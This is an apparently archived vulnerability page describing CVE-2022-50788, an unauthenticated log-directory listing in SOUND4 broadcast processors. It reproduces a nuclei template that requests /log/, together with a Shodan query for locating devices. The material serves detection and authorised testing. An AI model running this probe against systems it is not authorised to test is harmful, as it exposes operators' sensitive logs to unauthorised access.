---
title: 'sound4-directory-listing: SOUND4 Impact/Pulse/First/Eco <=2.x - Information Disclosure'
cve: ''
severity: 中危
type: ''
vendor: ''
product: sound4-directory-listing
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sound4-directory-listing.yaml
biupoc_url: https://poc.biu.life/ti/w8YfScmgdBcjFWjmEyCJ6KXMkYINW71vLJOx23OQHjWRp7aykEdrkZ5XhbXB20FvlHBA98SNZG3wfFyQhbspM-JvlKDT-uuNpC_1Rf9wpCC0_1mgDxk432yYFMocc5-kXf2k686WDMs9qTZw
references:
- https://www.vulncheck.com/advisories/sound-impactfirstpulseeco-x-information-disclosure-via-log-directory
- https://github.com/advisories/GHSA-9x83-xq9p-cxq5
- https://nvd.nist.gov/vuln/detail/CVE-2022-50788
- https://cve.imfht.com/detail/CVE-2022-50788?lang=en
- https://www.zeroscience.mk/advisories/ZSL-2022-5732.html
- https://www.zeroscience.mk/en/vulnerabilities/ZSL-2022-5732.php
- https://github.com/Cappricio-Securities/sound4-directory-listing
- https://packetstormsecurity.com/files/170263/SOUND4-IMPACT-FIRST-PULSE-Eco-2.x-Unauthenticated-File-Disclosure.html
- https://www.redpacketsecurity.com/cve-alert-cve-2022-50788-sound4-ltd-impact-pulse-first/
- https://www.exploit-db.com/exploits/51172
- https://cve.org/CVERecord?id=CVE-2022-50788
---

# sound4-directory-listing: SOUND4 Impact/Pulse/First/Eco <=2.x - Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/w8YfScmgdBcjFWjmEyCJ6KXMkYINW71vLJOx23OQHjWRp7aykEdrkZ5XhbXB20FvlHBA98SNZG3wfFyQhbspM-JvlKDT-uuNpC_1Rf9wpCC0_1mgDxk432yYFMocc5-kXf2k686WDMs9qTZw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：sound4-directory-listing
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The application is vulnerable to sensitive directory indexing / information disclosure vulnerability. An unauthenticated attacker can visit the log directory and disclose the server's log files containing sensitive and system information.

## PoC

```yaml
id: sound4-directory-listing

info:
  name: SOUND4 Impact/Pulse/First/Eco <=2.x - Information Disclosure
  author: arafatansari
  severity: medium
  description: |
    The application is vulnerable to sensitive directory indexing / information disclosure vulnerability. An unauthenticated attacker can visit the log directory and disclose the server's log files containing sensitive and system information.
  reference:
    - https://packetstormsecurity.com/files/170259/SOUND4-IMPACT-FIRST-PULSE-Eco-2.x-Information-Disclosure.html
    - https://www.zeroscience.mk/en/vulnerabilities/ZSL-2022-5732.php
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"SOUND4"
  tags: misconfig,listing,sound4,disclosure,packetstorm,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/log/"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "<title>Index of /log</title>"
          - "Parent Directory"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a00463044022031725fc24cfa279dc2cdbb47d7167762ceb5108c10cfcc039e3422acec30558702207267559943c9bbc3f864b56061111081232e42d9cf3e4a1ef15017484da55483:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sound4-directory-listing-sound4-impact-pulse-first-eco-2-x-information-disclosure.yaml`](../../pocs/2025/2025_sound4-directory-listing-sound4-impact-pulse-first-eco-2-x-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sound4-directory-listing.yaml
- https://www.vulncheck.com/advisories/sound-impactfirstpulseeco-x-information-disclosure-via-log-directory
- https://github.com/advisories/GHSA-9x83-xq9p-cxq5
- https://nvd.nist.gov/vuln/detail/CVE-2022-50788
- https://cve.imfht.com/detail/CVE-2022-50788?lang=en
- https://www.zeroscience.mk/advisories/ZSL-2022-5732.html
- https://www.zeroscience.mk/en/vulnerabilities/ZSL-2022-5732.php
- https://github.com/Cappricio-Securities/sound4-directory-listing
- https://packetstormsecurity.com/files/170263/SOUND4-IMPACT-FIRST-PULSE-Eco-2.x-Unauthenticated-File-Disclosure.html
- https://www.redpacketsecurity.com/cve-alert-cve-2022-50788-sound4-ltd-impact-pulse-first/
- https://www.exploit-db.com/exploits/51172
- https://cve.org/CVERecord?id=CVE-2022-50788
